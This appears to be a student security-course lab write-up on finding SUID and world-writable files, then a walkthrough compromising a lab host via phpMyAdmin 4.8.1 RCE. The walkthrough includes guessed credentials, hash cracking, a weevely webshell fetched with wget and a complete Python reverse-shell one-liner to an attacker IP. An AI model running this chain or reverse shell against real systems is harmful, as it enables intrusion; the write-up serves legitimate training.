## SUID

SUID makes it so the owner of the file will be the effective user within the Linux File Permissions. 

This can be set with a `sudo chmod u+s file_name`

![image](https://github.com/seabar24/SEC-335/assets/71162295/a27c92c3-94ba-4f28-82c9-7a996c7a63d8)

This example script can show who the effective user is when running [effective_user.c]()

We can use the following command to search for SUID files within Linux:
```
find / -perm -4000 2>/dev/null
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/8bf6895b-cae8-4d3c-874e-44104ec65265)

As we can see, the `effective_users` script that we have an SUID Flag set for is within this list.

## World Writable

World Writable files are dangerous if they need to be secured files as they are globally writable. 

In this example below, we can use the find command to lookup World Writable files with the `/etc` directory:
```
find /etc -perm -o+w 2>/dev/null
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/5dc59bc6-b82e-47d8-82aa-5854b4297c56)

In this example, I also used `grep` to find the `/etc/test.txt` as it's a REALLY long list to go through.

## Commands

- `find / -perm -4000 2>/dev/null` - Finds SUID files
- `find / -perm -o+w 2>/dev/null` - Finds World Writable Files

## Exploiting Nancurunir

Target IP Address: 10.0.5.28

![image](https://github.com/seabar24/SEC-335/assets/71162295/755a8c80-5887-452a-bcf5-d87150f73d4c)

![image](https://github.com/seabar24/SEC-335/assets/71162295/293624f6-71f7-484a-8ef1-4bb5a6339859)

Download gobuster using the following command:
```
sudo apt install gobuster
```

Then use the following `gobuster` command to enumerate the URIs and Directories within the target:
```
sudo gobuster dir -e -u http://10.0.5.28/ -w /usr/share/wordlists/dirb/common.txt
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/0dc65ca9-119d-4db3-a2c5-af5521bfd1a4)

The http://10.0.5.28/phpmyadmin/ is going to be very useful for obtaining a foothold within this Apache Server.

Guessing and check was used to gain access to the http://10.0.5.28/phpmyadmin/ page. This was found via checking the index.html page and using the phrase “shallnotpass” as the password and “gandalf” as the username.

![image](https://github.com/seabar24/SEC-335/assets/71162295/624a813c-7995-49a9-a15a-923d43555c51)

![image](https://github.com/seabar24/SEC-335/assets/71162295/c6545fa7-9889-43aa-b613-2e1c2f6d694b)

The version of phpmyadmin is 4.8.1. This is notable as there is an exploit that can be used to gain privileged access with the credentials found. Looking up on exploit-DB, there is a Remote Code Execution that can be done. Download the following [python code](https://www.exploit-db.com/exploits/50457) and enter credentials as shown below, and you should be able to execute commands getting information from the target.

![image](https://github.com/seabar24/SEC-335/assets/71162295/46ea45c6-a76d-458f-ab38-4add820a6703)

The commands can be executed after entering in the credentials. We will be using this to gain privileged access in a little bit.

Traversing the phpmyadmin site we can find the mysql database. Going further we can find a `users` table with all the users including root on the target.

![image](https://github.com/seabar24/SEC-335/assets/71162295/2cf20142-9606-47ed-886d-e2e72a237aea)

If we select `Edit` on root and scroll down, we can find the authentication_string.

![image](https://github.com/seabar24/SEC-335/assets/71162295/0629a6c1-9b20-4e55-9c8c-5be204fb2045)

Taking that hash, we can use a site like [Crackstation](https://crackstation.net/) to crack the hash and find a password `gandalfthewhite`.

![image](https://github.com/seabar24/SEC-335/assets/71162295/64552237-1ed3-476e-b5dc-d527ee7ef48a)

Since we cannot access the root directly, we will use `weevely` from our previous labs to generate a webshell to then make a reverse shell on the target.

![image](https://github.com/seabar24/SEC-335/assets/71162295/2962e189-1e60-4fa6-9205-5c35db0ae9d3)

I then use python3 to generate a http server on my Kali box. We will utilize the Remote Execution exploit from before to do a wget of our webshell file. We will then reverse shell into the target from here.


![image](https://github.com/seabar24/SEC-335/assets/71162295/64bd65b1-074f-4add-ac0b-b1da76ff8456)

![image](https://github.com/seabar24/SEC-335/assets/71162295/ab346e23-70c8-494e-ae42-2ea006945002)

![image](https://github.com/seabar24/SEC-335/assets/71162295/8c870a79-d962-4cfa-972d-53a604d4eaab)

Then I started a listener using the following commands:
> On my Kali Box
```
Nc -nlvp 4449
```
> On target
```
python3 -c “import sys, socket, os, pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((‘10.0.17.122’,4449));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(‘/bin/bash’);”
```

![image](https://github.com/seabar24/SEC-335/assets/71162295/cead62de-58f6-41b5-ac9e-f170c3e7e3fd)

![image](https://github.com/seabar24/SEC-335/assets/71162295/29221f78-1959-401e-aa78-acc94f920dbe)

After that doing a quick `su` to switch the user to gandalf and using the password from before, we can switch to gandalf and get the user flag and root flag

![image](https://github.com/seabar24/SEC-335/assets/71162295/e4cb2337-4480-441b-b372-561186016773)

## Remediation

Some remediation would be to not use simple passwords. A lot of the traversal/escalation to the next step of infiltration was due to simple passwords, and making more complex passwords of up to 12 characters at least would go a long way. Another would be to update phpmyadmin to a newer version as this exploit is most likely remedied by newer updates.